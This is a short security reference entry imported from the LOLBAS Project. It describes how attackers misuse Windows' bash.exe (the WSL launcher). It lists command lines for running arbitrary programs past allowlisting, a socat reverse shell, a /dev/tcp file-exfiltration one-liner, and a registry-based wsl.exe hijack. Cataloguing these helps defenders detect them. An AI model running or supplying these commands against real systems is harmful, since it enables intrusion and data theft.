---
title: "Bash.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, execute]
---
# Bash.exe

File used by Windows subsystem for Linux

## How attackers use it
- **Execute** (T1202): Executes executable from bash.exe
  `bash.exe -c "{CMD}"`
- **Execute** (T1202): Executes a reverse shell
  `bash.exe -c "socat tcp-connect:192.168.1.9:66 exec:sh,pty,stderr,setsid,sigint,sane"`
- **Execute** (T1202): Exfiltrate data
  `bash.exe -c 'cat {PATH:.zip} > /dev/tcp/192.168.1.10/24'`
- **AWL Bypass** (T1202): Executes executable from bash.exe
  `bash.exe -c "{CMD}"`
- **Execute** (T1218): When executed, `bash.exe` queries the registry value of `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Lxss\MSI\InstallLocation`, which contains a folder path (`c:\program files\wsl` by default). If the value points to another folder containing a file named `wsl.exe`, it will be executed instead of the legitimate `wsl.exe` in the program files folder.
  `bash.exe`

## Normal locations
- `C:\Windows\System32\bash.exe`
- `C:\Windows\SysWOW64\bash.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
